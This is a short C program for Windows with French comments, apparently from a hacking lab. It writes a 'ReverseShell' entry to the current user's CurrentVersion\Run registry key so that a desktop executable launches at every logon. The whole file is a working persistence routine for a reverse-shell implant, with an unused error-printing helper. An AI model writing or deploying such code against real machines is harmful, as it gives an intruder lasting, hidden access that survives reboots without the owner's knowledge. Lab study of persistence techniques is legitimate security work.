#include <winsock2.h>
#include <stdio.h>
#include <winreg.h>
#pragma comment(lib,"ws2_32")

int main(){
    // RegistryKey add = Registry.CurrentUser.OpenSubKey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true);
    // add.SetValue("Your App Name", "\"" + Application.ExecutablePath.ToString() + "\"");

    HKEY hKey;
    char *subKeyName = TEXT("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run");
    char *valueName = TEXT("ReverseShell");
    char *data = TEXT("C:\\Users\\lab\\Desktop\\main.exe"); 

    LONG openReg = RegOpenKeyExA(HKEY_CURRENT_USER, subKeyName, 0, KEY_WRITE, &hKey);
    LONG setReg = RegSetValueExA(hKey, valueName, 0, REG_SZ, data, strlen(data)+1);

    //clean up after ourselves
    RegCloseKey(hKey);
}

void printError(LONG code) {
    char *msg = NULL;
    FormatMessageA(
        FORMAT_MESSAGE_ALLOCATE_BUFFER |   // Windows alloue le buffer pour toi
        FORMAT_MESSAGE_FROM_SYSTEM     |   // cherche le message dans la table système
        FORMAT_MESSAGE_IGNORE_INSERTS,
        NULL,
        code,                              // le code d'erreur à traduire
        0,                                 // langue par défaut
        (LPSTR)&msg,                       // reçoit l'adresse du buffer alloué
        0,
        NULL
    );
    printf("Erreur %ld : %s", code, msg);
    LocalFree(msg);                        // libère ce que FormatMessage a alloué
}